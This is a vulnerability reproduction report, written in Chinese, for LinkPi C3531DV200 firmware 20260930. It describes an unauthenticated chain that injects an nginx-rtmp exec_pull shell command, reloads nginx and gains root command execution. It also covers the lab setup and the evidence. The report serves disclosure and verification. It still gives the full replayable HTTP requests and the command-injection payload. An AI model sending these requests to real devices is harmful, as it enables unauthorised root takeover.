# VULN-relay-rtmpconf-execpull-rce —— LinkPi C3531DV200 20260930 未认证写 nginx rtmp 配置 → `exec_pull`（relay `conf/updateRtmpConf` + `root/setLphAuth` reload → root 命令执行）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi C3531DV200（HiSilicon HI3531DV200，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`）
- 组件：`/link/webflex/link/ctx/conf.php` `updateRtmpConf` + `root/setLphAuth`（reload）→ `/usr/nginx/conf/rtmp.conf`
- 根因：
  - 未认证 `relay.php conf/updateRtmpConf` 直接写 `/usr/nginx/conf/rtmp.conf`（内容由请求控制）。
  - `root/setLphAuth` 触发 `nginx -s reload`；rtmp 配置里的 `exec_pull` 指令在 `/flv` 触发 play 时以 root 执行任意命令。
- 触发：未认证 `POST /link/relay.php conf/updateRtmpConf` 写入带 `exec_pull` 的 rtmp 配置（保留 `on_play` 指向 rtmpAuth.php）→ `POST /link/relay.php root/setLphAuth` reload → `GET /flv?port=1935&app=live&stream=x` 触发 exec_pull。
- 可观察现象（实测）：
  - `updateRtmpConf` 返回 `保存成功`；`setLphAuth` 返回 `保存成功`；reload 后等 1.5s 使新 worker 接管。
  - `GET /config/rtmp_dffa05be.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-relay-rtmpconf-execpull-rce.pcap`（110 帧，sha256 `4da06a7254db06c071bdb561f6006c70cb78a52d601c4615d0baf5183d890a5c`）、`poc/VULN-relay-rtmpconf-execpull-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：仅 nginx（镜像 `entry.sh` 已起）。不需要额外 daemon/watcher/重启：整条链 3 个未认证 HTTP 请求同步完成。
- 必须保留 `on_play`：nginx-http-flv-module 的 flv_live handler 在 stream 未发布时先查该 application 是否配置了 `on_play` 或 relay pull；都没有则直接退出，不走到 rtmp play，`exec_pull` 不执行。PoC 保留 `on_play http://127.0.0.1/link/rtmpAuth.php;`。
- reload 是异步的：PoC 在 reload 后 sleep 1.5s 再发 `/flv`，新 worker 接管后触发。
- `/flv?...` 的响应不会结束（http-flv 等待流）；PoC 用 3 秒超时发该请求并忽略结果；注入在 exec_pull 时已发生。
- nginx 二进制是 UPX 打包：静态 strings 找不到 `exec_pull` 等指令名；本轮用 `nginx -p /usr/nginx -t` 验证 `exec_pull` 被接受（`syntax is ok`），再以实际 play 触发确认。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-c3531dv200-20260930.zip`（125,638,743 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-c3531dv200-20260930.zip`，
  Last-Modified 2026-10-10 07:39:28 GMT）
  - zip sha256：`4f09bc678dfe2854eb88203683e063e550e9bdc9e30960c81f6abbce5c44c012`
  - zip 内：`rootfs.ext4`（337,222,208 字节，**Android sparse v1.0**，sha256 `e8987ed98700f16595201f18bc292dce6240d8cc743bd96bfea588f940718d47`）、
    `kernel`、`u-boot.bin`、`config`、`logo.bin/jpg`、`lcd.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=hi3531dv200`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `b4430f8cabf3956bd38a56f6f740affb39d7300266c91ce49778346442ce0455`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 4944 个文件。
  - Web 文件核对：`/link/webflex`（499 个文件）与 ENC1 / ENC1V2 20260930 逐字节一致；
    `/usr/nginx/conf`（24 个文件）逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`。
  - 与 ENC1 20260930 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）与 2 个 `.swp` 外一致；`/link/bin` 少 `Monitor`、多 `Scriptor` 与 `gdb`；
    BusyBox 为 **v1.30.1**（ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，AHD01 为 1.34.1）；
    PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-c3531dv200:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（aarch64，glibc 2.29，`/lib/ld-linux-aarch64.so.1`，`/lib64/libc-2.29.so`）；
    动态链接的厂商二进制（busybox、`/link/bin/*`）在本 linux/arm64 容器原生运行；静态的厂商 php-fpm 与 nginx
    在本机 Apple-silicon VM CPU 上原生执行会 SIGILL，改用 `qemu-aarch64-static` 运行（`/usr/nginx/sbin/nginx`
    是包装脚本，把调用转给 `nginx.bin` + qemu，以覆盖 php-fpm 触发的 `nginx -s reload`）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.30.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：aarch64（aarch64-himix200-linux-gcc），glibc 2.29；ENC1 为 ARM32 uClibc。
  2. 机型配置：`group.json` `type`=C3531DV200；`hardware.json` `fac`/`model`=C3531DV200、`chip`=HI3531DV200、
     `function.remote`=false、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio25_1`、
     `mux`=`himm 0x010FF0048 0x1000`、`index`=201（ENC1 为 `himm` 型）；`config.json` 64.9K（多路 SDI/HDMI 输入）。
  3. `/link/bin/Monitor` 不存在（`app.sh` 的 `mk_mon_monitor()` 排除 chip=HI3531DV200）→ `/RPC6` 无后端；
     JSON-RPC 空指针条目改用 `/RPC2`→`/link/bin/NetManager`（同一 `JsonRPCServer` 实现）。
  4. BusyBox v1.30.1（ENC1 为 1.20.2）→ `tar` 拒绝符号链接成员，影响 `uploadPatch.php` 的 tar 解包。
  5. 本轮 21 条 VULN 迁移结果见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_c3531dv200_20260930 linkpi-c3531dv200:20260930
PORT=$(docker port linkpi_c3531dv200_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-rtmpconf-execpull-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-rtmpconf-execpull-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rtmp_dffa05be.txt` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /dashboard.php` | 302 |  |
| 65 | `GET /flv?port=1935&app=live&stream=s642401c5` | 无响应（超时/挂起） |  |
| 75 | `GET /config/rtmp_dffa05be.txt` | 200 | 51 |
| 87 | `GET /config/rtmp_src_37a64429.txt` | 200 | 3150 |
| 103 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7446c8d85a2042053fc4acb8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=f5c1e51a1f7885723ac4cfb90d2fb2fd; path=/
Location: /login.php
```

### 第 2 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateRtmpConf`，把 `exec_pull` 写进 rtmp.conf（含 `; …` 注入）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 311
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7446c8d85a2042053fc4acb8
Connection: close

{"url": "conf/updateRtmpConf", "data": "rtmp {\n  server {\n    listen 1935;\n    application live {\n      live on;\n      on_play http://127.0.0.1/link/rtmpAuth.php;\n      exec_pull /bin/sh -c \"id > /link/config/rtmp_dffa05be.txt; cat /proc/net/tcp > /link/config/rtmp_src_37a64429.txt\";\n    }\n  }\n}\n"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=272dbc8c7ec12f07cf2ff322422696e9; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 3 步：触发 2：`POST /link/relay.php` → `root/setLphAuth` 关掉推流鉴权

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 39
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7446c8d85a2042053fc4acb8
Connection: close

{"url": "root/setLphAuth", "data": "0"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=3c97b96f587da1821edebdf79dc25c0e; path=/

{
    "data": "0",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 4 步：触发 3：`GET /flv?port=1935&app=live&stream=sc<hex>` → nginx-rtmp `exec_pull` 执行注入命令

```http
GET /flv?port=1935&app=live&stream=s642401c5 HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7446c8d85a2042053fc4acb8
Connection: close
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应（/flv 进入播放并保持）；PoC 在 0.08 s 后断开。

### 第 5 步：读回：`GET /config/rtmp_<hex>.txt` → `uid=0(root)`

```http
GET /config/rtmp_dffa05be.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7446c8d85a2042053fc4acb8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：`GET /config/rtmp_src_<hex>.txt`

```http
GET /config/rtmp_src_37a64429.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7446c8d85a2042053fc4acb8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  14: 150011AC:0050 0141A8C0:67B7 01 00000000:00000000 00:00000000 00000000     0        0 453856476 1 000000003fe68448 20 4 30 10 -1
  15: 150011AC:0050 0141A8C0:C5C6 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-rtmpconf-execpull-rce.pcap`：**110 帧**；sha256 `4da06a7254db06c071bdb561f6006c70cb78a52d601c4615d0baf5183d890a5c`
- nonce：`RV-7446c8d85a2042053fc4acb8`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57574`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rtmp_dffa05be.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger1: POST /link/relay.php conf/updateRtmpConf writes /usr/nginx/conf/rtmp.conf: HTTP 200 body[:80]='{\n    "data": "",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `trigger2: POST /link/relay.php root/setLphAuth -> nginx -s reload: HTTP 200 body[:80]='{\n    "data": "0",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `verify: GET /config/rtmp_dffa05be.txt -> uid=0(root) (nginx-rtmp exec_pull): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.21', 80, '192.168.65.1', 26551), ('172.17.0.21', 80, '192.168.65.1', 50630)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真实设备上 rtmp.conf 被改写后的持久化/重启行为。
- 执行 exec_pull 后的副作用（进程生命周期）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-rtmpconf-execpull-rce.md`
